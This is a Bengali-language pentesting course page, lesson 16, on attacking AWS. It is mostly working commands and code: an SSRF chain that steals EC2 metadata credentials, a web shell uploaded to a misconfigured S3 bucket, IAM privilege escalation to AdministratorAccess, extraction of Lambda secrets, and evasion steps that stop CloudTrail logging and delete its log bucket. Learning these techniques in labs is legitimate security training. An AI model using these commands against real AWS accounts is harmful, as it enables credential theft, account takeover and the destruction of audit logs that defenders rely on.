# ক্লাস ১৬: AWS Cloud Pentesting — IAM, S3, Lambda ও EC2 ☁️

> **লেভেল:** Master | **প্রয়োজনীয় জ্ঞান:** Linux, HTTP, Cloud concepts

---

## 🎯 এই ক্লাসে যা শিখবেন

- AWS Security fundamentals (IAM, S3, EC2)
- AWS credential theft ও privilege escalation
- S3 bucket misconfiguration
- Lambda ও API Gateway vulnerabilities
- EC2 Instance Metadata Service (IMDS) abuse
- AWS CLI pentesting automation

---

## ১. AWS Security Overview

```
AWS Attack Surface:

IAM (Identity & Access Management):
├── Users, Groups, Roles, Policies
├── Access Keys → API access
├── Assume Role → temporary credentials
└── Common issue: overly permissive policies

Storage:
├── S3 Buckets → public? ACL misconfiguration?
├── EBS Snapshots → public? sensitive data?
└── Secrets Manager / Parameter Store → hardcoded secrets?

Compute:
├── EC2 → IMDS attack (metadata = credentials!)
├── Lambda → code injection, environment vars
├── ECS/EKS → container privilege escalation
└── CloudFormation → IAC secret exposure

Network:
├── Security Groups → overly open ports
├── VPC → internal services exposed?
└── API Gateway → authentication bypass?
```

---

## ২. AWS Reconnaissance

```bash
# ─── Credential থেকে শুরু করুন ─────────────────────────
# Leaked credentials: GitHub, S3, .env files, hardcoded in app

# AWS CLI configure করুন:
aws configure
# AWS Access Key ID: AKIA...
# AWS Secret Access Key: ...
# Default region: us-east-1

# Identity verify করুন:
aws sts get-caller-identity
# → Account ID, UserID, ARN

# Enumerate permissions:
aws iam get-user
aws iam list-attached-user-policies --user-name username
aws iam list-user-policies --user-name username
aws iam get-policy --policy-arn arn:aws:iam::ACCOUNT:policy/PolicyName

# ─── Automated Enumeration ───────────────────────────────
# enumerate-iam (github.com/andresriancho/enumerate-iam):
python3 enumerate-iam.py --access-key AKIA... --secret-key SECRET...

# cloudsplaining — IAM policy analysis:
pip3 install cloudsplaining
cloudsplaining download --profile default
cloudsplaining analyze --input-file account.json
```

---

## ৩. S3 Bucket Enumeration ও Exploitation

```bash
# ─── Public Bucket খুঁজুন ────────────────────────────────
# Method 1: URL guessing
curl https://BUCKET-NAME.s3.amazonaws.com/
# → ListBucketResult = public!

# Method 2: Tools
# S3Scanner:
pip3 install s3scanner
s3scanner scan --bucket target-company-backup

# trufflehog:
trufflehog s3 --bucket=my-bucket --only-verified

# ─── Bucket Contents দেখুন ───────────────────────────────
aws s3 ls s3://bucket-name --no-sign-request  # public bucket
aws s3 ls s3://bucket-name                     # authenticated

# ─── Download করুন ───────────────────────────────────────
aws s3 cp s3://bucket-name/sensitive.pdf . --no-sign-request

# ─── Interesting files খুঁজুন ────────────────────────────
aws s3 ls s3://bucket-name --recursive | grep -E "\.(env|config|bak|sql|key|pem)"

# ─── ACL Misconfiguration ─────────────────────────────────
# যদি s3:PutObject permission থাকে:
aws s3 cp malware.php s3://vulnerable-bucket/upload/shell.php
# → https://vulnerable-bucket.s3.amazonaws.com/upload/shell.php → Web Shell!

# ─── Bucket Policy মিসকনফিগ ─────────────────────────────
aws s3api get-bucket-policy --bucket bucket-name
aws s3api get-bucket-acl --bucket bucket-name
```

---

## ৪. EC2 Instance Metadata Service (IMDS) Attack

```bash
# IMDS = EC2 instance নিজের info পায় এখান থেকে
# URL: http://169.254.169.254/latest/meta-data/
# SSRF vulnerability থাকলে → aws credentials চুরি সম্ভব!

# ─── Direct IMDS access (EC2 থেকে) ──────────────────────
curl http://169.254.169.254/latest/meta-data/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/EC2RoleName

# Response:
# {
#   "AccessKeyId": "ASIA...",
#   "SecretAccessKey": "...",
#   "Token": "..."   ← Temporary credentials!
# }

# ─── SSRF → IMDS ───────────────────────────────────────
# Server-side SSRF vulnerability থাকলে:
import requests

# Target has SSRF at /proxy?url=
ssrf_url = "https://target.com/proxy?url=http://169.254.169.254/latest/meta-data/"
r = requests.get(ssrf_url)
print(r.text)

# Role list পান:
role_ssrf = "https://target.com/proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
role_name = requests.get(role_ssrf).text.strip()

# Credentials পান:
creds_ssrf = f"https://target.com/proxy?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/{role_name}"
creds = requests.get(creds_ssrf).json()

# ─── Stolen credentials ব্যবহার করুন ──────────────────
import os
os.environ["AWS_ACCESS_KEY_ID"] = creds["AccessKeyId"]
os.environ["AWS_SECRET_ACCESS_KEY"] = creds["SecretAccessKey"]
os.environ["AWS_SESSION_TOKEN"] = creds["Token"]
# aws sts get-caller-identity → victim EC2 role!
```

---

## ৫. IAM Privilege Escalation

```bash
# ─── Common PrivEsc paths ─────────────────────────────────

# 1. iam:CreateAccessKey → অন্য user এর key তৈরি করুন
aws iam create-access-key --user-name admin-user

# 2. iam:AttachUserPolicy → নিজেকে AdministratorAccess দিন
aws iam attach-user-policy \
  --user-name your-user \
  --policy-arn arn:aws:iam::aws:policy/AdministratorAccess

# 3. iam:CreateLoginProfile → password set করুন
aws iam create-login-profile --user-name admin-user --password 'H@cked123!'

# 4. iam:PassRole + ec2:RunInstances → privileged EC2 চালান
# → EC2 তে admin role attach করুন → IMDS → admin credentials!
aws ec2 run-instances \
  --image-id ami-12345678 \
  --instance-type t2.micro \
  --iam-instance-profile Name=AdminRole

# 5. lambda:CreateFunction + lambda:InvokeFunction + iam:PassRole
aws lambda create-function \
  --function-name privesc \
  --runtime python3.9 \
  --role arn:aws:iam::ACCOUNT:role/AdminRole \
  --handler lambda_function.lambda_handler \
  --zip-file fileb://function.zip

# ─── Automated PrivEsc: Pacu ────────────────────────────
# github.com/RhinoSecurityLabs/pacu
python3 pacu.py
# run iam__privesc_scan
# run iam__enum_permissions
```

---

## ৬. Lambda Function Exploitation

```python
# Lambda environment variables এ secrets থাকে প্রায়ই
# Code injection, SSRF, ৎ deserialization সবই হতে পারে

# ─── Lambda Function চুরি করা (যদি iam:GetFunction থাকে) ──
import boto3
client = boto3.client("lambda")
func = client.get_function(FunctionName="sensitive-function")
download_url = func["Code"]["Location"]  # Signed S3 URL!
# → wget এই URL → source code পান!

# ─── Lambda Environment Variables ────────────────────────────
response = client.get_function_configuration(FunctionName="my-function")
env_vars = response.get("Environment", {}).get("Variables", {})
for k, v in env_vars.items():
    print(f"{k} = {v}")  # DB passwords, API keys!

# ─── Lambda SSRF (যদি user input URL fetch করে) ──────────
# Lambda function → নিজের IMDS:
# http://169.254.169.254/latest/meta-data/iam/security-credentials/

# ─── Event Injection ──────────────────────────────────────
# Lambda এর Event এ JSON injection:
client.invoke(
    FunctionName="process-data",
    Payload=b'{"user_input": "../../../../etc/passwd"}'  # Path traversal!
)
```

---

## ৭. CloudTrail Evasion

```bash
# CloudTrail = AWS API call logging
# কিভাবে আপনার activity কমাবেন:

# ─── Low Noise Commands (read only) ──────────────────────
aws s3 ls  # → এটি CloudTrail log এ থাকে কিন্তু কম suspicious
aws iam get-user  # → read-only call

# ─── CloudTrail disable করার চেষ্টা ─────────────────────
aws cloudtrail delete-trail --name trail-name
# → এটি নিজেই log হয়! আর Guardian / Security Hub alert পাঠাবে!

# ─── Stealth technique ───────────────────────────────────
# Unusual region ব্যবহার করুন (যেখানে CloudTrail নেই):
aws ec2 describe-instances --region ap-southeast-3

# ─── Log Tampering ───────────────────────────────────────
aws cloudtrail stop-logging --name trail-name
# CloudTrail S3 bucket থেকে logs delete:
aws s3 rm s3://cloudtrail-bucket --recursive

# OPSEC:
# - CloudShell ব্যবহার করুন → কম suspicious
# - Lambda থেকে API call করুন (Lambda execution logs আলাদা)
# - Dormant credentials → rare usage patterns
```

---

## ✅ চেকলিস্ট

- [ ] AWS CLI setup ও identity check করেছি
- [ ] IAM permissions enumerate করেছি
- [ ] S3 public bucket খুঁজে পেয়েছি
- [ ] IMDS endpoint থেকে credentials পেয়েছি
- [ ] IAM PrivEsc path বুঝি (কমপক্ষে ২টি)
- [ ] Lambda function source code extract করেছি
- [ ] Pacu tool setup করেছি
- [ ] CloudGoat (vulnerable AWS lab) করেছি

---

[⬅️ Class 15: Race Conditions](class-15.md) | [🏠 হোম](README.md) | [➡️ Class 17: Azure & GCP Hacking](class-17.md)
